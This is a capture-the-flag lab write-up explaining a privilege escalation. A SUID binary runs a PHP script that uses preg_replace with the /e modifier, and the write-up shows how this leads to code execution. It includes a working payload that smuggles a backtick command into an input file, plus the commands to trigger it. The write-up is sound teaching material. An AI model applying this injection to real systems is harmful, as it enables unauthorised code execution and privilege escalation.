## 🧩 Solution

### 1️⃣ Check the available files and permissions

Start by listing the directory contents:

```bash id="l06a1"
ls -l
```

You should see:

```id="l06a2"
-rwsr- 1 flag06 level06 7503 Aug 30  2015 level06
-rwxr- 1 flag06 level06  356 Mar  5  2016 level06.php
```

Important observations:

* `level06` is a **SUID binary**
* It is owned by **`flag06`**
* When executed, it runs with **`flag06`’s privileges**

This makes it a strong candidate for privilege escalation.


### 2️⃣ Inspect `level06.php`

The binary internally calls `level06.php`, so examine its logic.

The PHP script:

* Reads the contents of a file passed as argument
* Uses `preg_replace()` with the `/e` modifier
* The `/e` modifier **evaluates the replacement as PHP code**

⚠️ This is dangerous because it allows **arbitrary code execution** if we control the input file.


### 3️⃣ Craft a malicious payload

Create a file that injects a command execution:

```bash id="l06a3"
echo '[x ${`getflag`}]' > /tmp/flag06.txt
```

Explanation:

* The `/e` modifier evaluates the replacement
* The backticks execute a shell command
* `getflag` will be executed with `flag06` privileges


### 4️⃣ Execute the SUID binary

Run the vulnerable program with your crafted file:

```bash id="l06a4"
./level06 /tmp/flag06.txt
```

What happens internally:

* The binary launches the PHP script
* The script processes your payload
* `getflag` is executed as `flag06`
* The flag is printed to standard output

Example output:

```id="l06a5"
PHP Notice: Undefined variable: Check flag. Here is your token : <flag_token>
 in /home/user/level06/level06.php(4) : regexp code on line 1
```